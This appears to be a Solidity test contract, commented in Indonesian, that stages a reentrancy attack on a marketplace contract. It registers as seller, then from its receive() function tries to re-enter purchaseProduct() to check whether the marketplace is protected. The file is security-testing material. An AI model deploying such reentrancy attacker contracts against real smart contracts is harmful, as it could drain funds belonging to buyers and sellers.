// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

/**
 * KONTRAK PENYERANG (Attacker Contract) — VERSI DIPERBAIKI
 *
 * Catatan revisi: pada Marketplace.sol, ETH hasil transaksi dikirim ke
 * SELLER (bukan ke buyer). Agar receive() pada kontrak ini benar-benar
 * terpicu, Attacker harus berperan sebagai PENJUAL (seller), bukan
 * pembeli. Fungsi list() di bawah ini menambahkan produk ke Marketplace
 * dengan alamat kontrak Attacker sebagai seller-nya.
 *
 * Alur pengujian:
 * 1. Attacker mendaftarkan produk melalui list() -> attacker jadi seller.
 * 2. Akun lain (buyer sah) memanggil purchaseProduct().
 * 3. Marketplace mengirim ETH ke Attacker (karena attacker = seller),
 *    memicu receive().
 * 4. Di dalam receive(), Attacker mencoba memanggil purchaseProduct()
 *    lagi untuk produk yang sama sebelum "menyerah" menerima ETH.
 * 5. Jika Marketplace tidak menerapkan Checks-Effects-Interactions,
 *    percobaan ini bisa berhasil menggandakan efek transaksi.
 */

interface IMarketplace {
    function createProduct(
        string memory _name,
        uint _price,
        string memory _description,
        string memory _image,
        string memory _category
    ) external;

    function purchaseProduct(uint _id) external payable;
}

contract ReentrancyAttacker {
    IMarketplace public target;
    uint public targetProductId;
    uint public attackCount;
    uint public maxAttacks;
    uint public lastAttemptedValue;

    constructor(address _target) {
        target = IMarketplace(_target);
        maxAttacks = 3;
    }

    // Attacker mendaftar sebagai PENJUAL di Marketplace.
    // msg.sender di dalam Marketplace akan tercatat sebagai alamat
    // kontrak Attacker ini, karena panggilan berasal dari kontrak ini.
    function list(
        string memory _name,
        uint _price,
        string memory _description,
        string memory _image,
        string memory _category
    ) external {
        target.createProduct(_name, _price, _description, _image, _category);
        targetProductId = 0; // di-set eksplisit oleh test setelah tahu productId
    }

    function setTargetProductId(uint _id) external {
        targetProductId = _id;
    }

    // Dipicu otomatis saat Attacker (sebagai seller) menerima ETH
    // dari Marketplace di dalam purchaseProduct().
    receive() external payable {
        attackCount++;
        lastAttemptedValue = msg.value;
        if (attackCount < maxAttacks) {
            try target.purchaseProduct{value: msg.value}(targetProductId) {
                // Jika baris ini tereksekusi tanpa revert, berarti
                // Marketplace RENTAN terhadap reentrancy.
            } catch {
                // Percobaan re-entry ditolak Marketplace (isSold sudah
                // true / validasi lain) -> Marketplace TERLINDUNGI.
            }
        }
    }

    function withdraw() external {
        payable(msg.sender).transfer(address(this).balance);
    }

    function getBalance() external view returns (uint) {
        return address(this).balance;
    }
}
